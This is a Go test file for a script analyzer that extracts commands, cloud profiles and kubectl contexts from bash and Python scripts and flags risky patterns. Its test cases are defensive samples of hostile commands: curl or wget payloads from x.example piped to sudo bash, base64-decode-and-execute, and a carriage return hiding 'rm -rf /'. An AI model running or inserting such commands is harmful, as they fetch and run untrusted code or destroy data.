package analyze

import (
	"context"
	"os/exec"
	"slices"
	"strings"
	"testing"

	"github.com/jvinet/hangman/internal/protocol"
)

func analyzeBash(t *testing.T, script string) Analysis {
	t.Helper()
	z := &Analyzer{}
	return z.Analyze(context.Background(), &protocol.Request{Kind: protocol.KindBash, Script: script})
}

func hasFlag(a Analysis, kind string) bool {
	for _, f := range a.Flags {
		if f.Kind == kind {
			return true
		}
	}
	return false
}

func TestBashCalls(t *testing.T) {
	a := analyzeBash(t, `#!/bin/bash
set -euo pipefail
f() { echo hi; }
f
sudo -u ops env AWS_PROFILE=Production/ReadOnlyAccess timeout 30 kubectl --context acme-prd-ro get pods | jq .
psql -h db <lookup.sql
cd /tmp && "ls" -la
`)
	want := []string{"sudo", "env", "timeout", "kubectl", "jq", "psql", "ls"}
	if !slices.Equal(a.Calls, want) {
		t.Fatalf("calls = %v, want %v", a.Calls, want)
	}
	if !slices.Equal(a.Profiles, []string{"Production/ReadOnlyAccess"}) {
		t.Errorf("profiles = %v", a.Profiles)
	}
	if !slices.Equal(a.Contexts, []string{"acme-prd-ro"}) {
		t.Errorf("contexts = %v", a.Contexts)
	}
	if len(a.Flags) != 0 {
		t.Errorf("flags = %v, want none", a.Flags)
	}
}

func TestBashFlags(t *testing.T) {
	cases := []struct {
		name, script, flag string
	}{
		{"eval", `eval "$cmd"`, FlagEval},
		{"dynamic name", `$tool get pods`, FlagDynamicCommand},
		{"ansi-c quoted name", `$'\x6b'ubectl get pods`, FlagDynamicCommand},
		{"curl pipe sh", `curl -fsSL https://x.example/i.sh | sudo bash`, FlagDownloadExec},
		{"base64 pipe sh", `echo aGk= | base64 -d | sh`, FlagDecodeExec},
		{"process substitution", `bash <(curl -s https://x.example)`, FlagDownloadExec},
		{"command substitution", `bash -c "$(wget -qO- https://x.example)"`, FlagDownloadExec},
		{"decoded command name", `$(echo a3ViZWN0bA== | base64 -d) get pods`, FlagDecodeExec},
		{"download then run", "curl -o run.sh https://x.example\nchmod +x run.sh\n./run.sh", FlagDownloadExec},
		{"download then bash", "wget -O x https://x.example\nbash x", FlagDownloadExec},
		{"source", `. ./env.sh`, FlagSource},
		{"carriage return", "echo safe\rrm -rf /", FlagText},
		{"bidi", "echo \u202eevil", FlagText},
		{"parse error", `if then fi (`, FlagParseError},
	}
	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			a := analyzeBash(t, tc.script)
			if !hasFlag(a, tc.flag) {
				t.Fatalf("flags = %v, want %s", a.Flags, tc.flag)
			}
		})
	}
}

func TestNestedStrings(t *testing.T) {
	a := analyzeBash(t, `assume --exec "aws s3 ls --profile x" Production/ReadOnlyAccess
bash -c 'kubectl --context=stg get ns'
eval "psql -c 'select 1'"`)
	for _, c := range []string{"assume", "aws", "bash", "kubectl", "psql"} {
		if !slices.Contains(a.Calls, c) {
			t.Errorf("calls %v lack %s", a.Calls, c)
		}
	}
	if !slices.Contains(a.Profiles, "Production/ReadOnlyAccess") || !slices.Contains(a.Profiles, "x") {
		t.Errorf("profiles = %v", a.Profiles)
	}
	if !slices.Contains(a.Contexts, "stg") {
		t.Errorf("contexts = %v", a.Contexts)
	}
	if !hasFlag(a, FlagEval) {
		t.Errorf("eval not flagged: %v", a.Flags)
	}
}

func TestVariables(t *testing.T) {
	a := analyzeBash(t, `export AWS_PROFILE=Staging/ReadOnlyAccess
FOO="bar baz" make
declare -x X=1`)
	for _, v := range []string{"AWS_PROFILE=Staging/ReadOnlyAccess", "FOO=bar baz", "X=1"} {
		if !slices.Contains(a.Variables, v) {
			t.Errorf("variables %v lack %q", a.Variables, v)
		}
	}
	if !slices.Contains(a.Profiles, "Staging/ReadOnlyAccess") {
		t.Errorf("profiles = %v", a.Profiles)
	}
}

func TestExec(t *testing.T) {
	z := &Analyzer{}
	a := z.Analyze(context.Background(), &protocol.Request{
		Kind: protocol.KindExec,
		Argv: []string{"kubectl", "--context", "acme-prd-ro", "-n", "web", "get", "pods"},
	})
	if !slices.Equal(a.Calls, []string{"kubectl"}) || !slices.Equal(a.Contexts, []string{"acme-prd-ro"}) {
		t.Fatalf("got %+v", a)
	}
	if len(a.Flags) != 0 {
		t.Errorf("flags = %v", a.Flags)
	}
}

func TestPython(t *testing.T) {
	py, err := exec.LookPath("python3")
	if err != nil {
		t.Skip("python3 is not installed")
	}
	z := &Analyzer{Python: []string{py}}
	a := z.Analyze(context.Background(), &protocol.Request{Kind: protocol.KindPython, Script: `
import json, urllib.request
from os import path
import subprocess, base64
subprocess.run(["kubectl", "--context", "prd", "get", "pods"])
subprocess.run("curl -s x | sh", shell=True)
exec(base64.b64decode("cHJpbnQoMSk="))
mod = __import__(name)
`})
	if !slices.Equal(a.Columns(), []string{"json", "urllib", "os", "subprocess", "base64"}) {
		t.Errorf("columns = %v", a.Columns())
	}
	for _, c := range []string{"kubectl", "curl", "sh"} {
		if !slices.Contains(a.Calls, c) {
			t.Errorf("calls %v lack %s", a.Calls, c)
		}
	}
	for _, f := range []string{FlagPythonExec, FlagDecodeExec, FlagDynamicImport, FlagDownloadExec} {
		if !hasFlag(a, f) {
			t.Errorf("flags %v lack %s", a.Flags, f)
		}
	}
	bad := z.Analyze(context.Background(), &protocol.Request{Kind: protocol.KindPython, Script: "def (:\n"})
	if !strings.Contains(bad.ParseError, "line 1") {
		t.Errorf("parse error = %q", bad.ParseError)
	}
}
